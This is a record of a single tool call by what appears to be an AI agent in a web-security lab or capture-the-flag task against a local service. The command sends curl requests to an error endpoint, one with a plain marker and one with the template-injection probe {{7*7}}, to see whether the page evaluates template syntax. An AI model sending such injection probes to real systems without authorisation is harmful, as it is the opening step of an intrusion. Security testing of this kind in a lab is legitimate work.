# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对比 error_message 正常标记与模板语法在页面中的实际渲染位置","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 echo '--- full body normal ---' \u0026\u0026 curl -s -b cj.txt 'http://127.0.0.1:32931/error?error_type=not_implemented.html\u0026error_message=MARKER123' | sed -n '25,60p' \u0026\u0026 echo '--- 7*7 ---' \u0026\u0026 curl -s -b cj.txt 'http://127.0.0.1:32931/error?error_type=not_implemented.html\u0026error_message=%7B%7B7*7%7D%7D' | sed -n '25,60p'","timeout":30},"identifier":"error_message_render_check"}
```

